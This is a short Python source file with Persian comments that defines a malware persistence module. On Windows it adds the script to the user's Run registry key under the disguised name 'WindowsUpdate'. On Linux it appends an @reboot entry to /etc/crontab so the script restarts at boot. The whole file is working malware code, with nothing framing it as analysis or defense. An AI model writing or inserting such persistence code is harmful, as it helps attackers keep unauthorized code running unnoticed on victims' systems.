import platform
import os

class PersistenceModule:
    def __init__(self, config):
        self.config = config
        
    def install(self):
        if platform.system() == "Windows":
            # افزودن به رجیستری Run
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as regkey:
                winreg.SetValueEx(regkey, "WindowsUpdate", 0, winreg.REG_SZ, os.path.abspath(__file__))
        else:  # Linux
            # افزودن به crontab
            cron_line = f"@reboot python3 {os.path.abspath(__file__)} &\n"
            with open("/etc/crontab", "a") as f:
                f.write(cron_line)